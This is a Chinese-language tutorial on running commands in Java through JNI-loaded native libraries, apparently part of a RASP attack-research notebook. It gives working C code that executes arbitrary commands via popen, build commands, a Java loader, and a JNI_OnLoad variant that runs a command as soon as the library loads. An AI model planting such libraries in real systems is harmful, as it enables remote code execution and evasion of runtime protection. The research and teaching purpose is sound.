---
title: "JNI加载动态库执行恶意代码"
slug: nyuvvqy6i6zvbunv
doc_id: 272404645
category: "运行时安全"
path: "运行时安全 / RASP / 攻"
created: 2026-06-03 05:43
updated: 2026-06-04 01:56
words: 5042
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/nyuvvqy6i6zvbunv
---
# 前言
<font style="color:rgb(102, 102, 102);">Jni全称java native interface，可以将它分为三部分，native代表当前程序运行的本地环境，一般指windows/linux，而这些操作系统都是通过C/C++实现的，所以native通常也指C/C++语言，interface代表java跟native两者之间的通信接口，一个Native Method就是一个java调用非java代码的接口，jni可以实现java和C/C++通信。</font>

<font style="color:rgb(102, 102, 102);"></font>

# <font style="color:rgb(102, 102, 102);">代码实现</font>
<font style="color:rgb(102, 102, 102);">利用Jni加载动态链接RCE的步骤：</font>

1. <font style="color:rgb(102, 102, 102);">编写一个 java 文件，其中定义一个 native 方法，然后使用 javac 编译得到 .class 文件</font>
2. <font style="color:rgb(102, 102, 102);">使用 javah 进行对 .class 文件进行处理，得到编写 C 代码所需的头文件。</font>
3. <font style="color:rgb(102, 102, 102);">编写命令执行的 C 语言实现</font>
4. <font style="color:rgb(102, 102, 102);">将编写的 C 代码编译为 lib 或者 dll（注意jdk版本要与目标机器的jdk保持一致）</font>
5. <font style="color:rgb(102, 102, 102);">编写一个 Java 类调用 System.loadLibrary 方法加载 dll 文件。、</font>

## <font style="color:rgb(102, 102, 102);">native方法定义</font>
```plain
public class EvilClass {
    public static native String execCmd(String cmd);
}
```

编译成class



## 生成C代码头文件
<font style="color:rgb(102, 102, 102);">java低版本</font>

```plain
javah -jni 全限定类名
```

<font style="color:rgb(102, 102, 102);">java10之后用法</font><font style="color:rgb(102, 102, 102);"> </font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">-h .</font>`<font style="color:rgb(102, 102, 102);"> </font><font style="color:rgb(102, 102, 102);">表示将生成的 JNI 头文件保存到当前目录。</font>

```plain
javac -h . EvilClass.java
```

<font style="color:rgb(102, 102, 102);">这个命令用于为 Java 类 </font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">EvilClass.java</font>`<font style="color:rgb(102, 102, 102);"> 中声明的本地方法生成 C 语言头文件</font>  
 

## C文件编写
现在我们需要写出这个C函数的C语言实现，<font style="color:rgb(102, 102, 102);">编写EvilClass.c实现了接受cmd，执行系统命令并且包含了之前的头文件，可以让java调用</font>

```plain
#include <string.h>
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <stdlib.h>
#include "moon5_fun_JNI_EvilClass.h"

int execmd(const char *cmd, char *result)
{
    char buffer[1024*12];              //定义缓冲区
    FILE *pipe = popen(cmd, "r"); //打开管道，并执行命令
    if (!pipe)
        return 0; //返回0表示运行失败

    while (!feof(pipe))
    {
        if (fgets(buffer, 128, pipe))
        { //将管道输出到result中
            strcat(result, buffer);
        }
    }
    pclose(pipe); //关闭管道
    return 1;      //返回1表示运行成功
}
JNIEXPORT jstring JNICALL Java_moon5_fun_JNI_EvilClass_execCmd(JNIEnv *env, jclass class_object, jstring jstr)
{

    const char *cstr = (*env)->GetStringUTFChars(env, jstr, NULL);
    char result[1024 * 12] = ""; //定义存放结果的字符串数组
    if (1 == execmd(cstr, result))
    {
       // printf(result);
    }

    char return_messge[100] = "";
    strcat(return_messge, result);
    jstring cmdresult = (*env)->NewStringUTF(env, return_messge);
    //system();

    return cmdresult;
}
```

编译生成d动态链接库文件

Linux下：

```plain
gcc -fPIC -I $JAVA_HOME/include  -I $JAVA_HOME/include/linux -shared -o libcmd.so EvilClass.c
```

Windows下：

```plain
gcc -I "$env:JAVA_HOME\include" -I "$env:JAVA_HOME\include\win32" -shared -o libcmd.dll EvilClass.c
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780467252749-14a770e7-3617-4b23-84db-bad9027fa87e.png)



## 加载动态链接库
<font style="color:rgb(102, 102, 102);">后续使用 </font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">System.loadLibrary("libname");</font>`<font style="color:rgb(102, 102, 102);"> 或 </font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">System.load("/libpath")</font>`<font style="color:rgb(102, 102, 102);"> 加载即可，注意前者是在</font>`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">java.library.path</font>`<font style="color:rgb(102, 102, 102);">中找dll，后者要用完整的路径自定义so，加载完就可以正常调用对应的native方法了</font>

<font style="color:rgb(106, 115, 125);">这个java.library.path是java搜索共享库的路径，如果用loadLibrary方法的话，他是不能带路径的，只能从java.library.path中搜索并加载，所以要用loadLibrary方法加载dll的话需要确保dll在搜寻路径下面</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780487320423-ef6fe9e1-4f0a-44c5-b3bb-551f83413bbc.png)

```plain
public class Exp {
    public static void main(String[] args) {
        System.out.println(System.getProperty("java.library.path"));
        System.loadLibrary("libcmd");
        EvilClass example = new EvilClass();
        String res= example.execCmd("whoami"); // 调用native方法
        System.out.println(res);
    }}
```

注意需要确保Java虚拟机和DLL的文件架构要匹配，否则会报错

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780487554812-5ec9c3b0-e06c-417e-9271-3e19b077572c.png)

先确保gcc支持多架构，运行gcc -v，如果是i686-w64-mingw32，那么需要安装** MinGW-w64 的 64 位版本**

[**https://www.msys2.org/**](https://www.msys2.org/)

下载并运行，打开 **MSYS2 UCRT64** 终端，输入下面命令开始安装

```plain
pacman -S mingw-w64-ucrt-x86_64-gcc
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780487858029-9af00a79-973a-4245-a084-0dde7162987e.png)

安装完配置好环境变量后就可以重新开启一个终端开始使用了

```plain
D:\develop\C\ucrt64\bin
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780488217811-6283c43c-45ee-4333-9891-afad141a9d84.png)

重新编译lib文件，加上-m64参数

```plain
gcc -m64 -I "$env:JAVA_HOME\include" -I "$env:JAVA_HOME\include\win32" -shared -o libcmd.dll EvilClass.c
```

重新运行。成功执行RCE

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780493141992-45509131-dfe1-425e-87fe-a2ea614267c2.png)



# JNI深入利用：加载时执行恶意代码
<font style="color:rgb(102, 102, 102);">我们上面实现了调用so加载恶意方法，然后调用恶意方法实现rce。那么我们思考一下能不能跳过调用恶意函数，加载的时候就可以直接RCE？</font>

## <font style="color:rgb(102, 102, 102);">利用JNI_OnLoad</font>
`<font style="color:rgb(102, 102, 102);background-color:rgba(27, 31, 35, 0.05);">JNI_OnLoad</font>`<font style="color:rgb(102, 102, 102);"> 函数确实是一个可选的 JNI 函数，用于在本地库被加载到 JVM 时执行初始化工作。这个函数在 Java 程序调用本地方法之前会被自动调用一次</font>

```plain
#include <stdlib.h>
#include <jni.h>
JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {

    system("calc");
    //system("touch success");
    return JNI_VERSION_1_8;
}
```

生成动态库链接
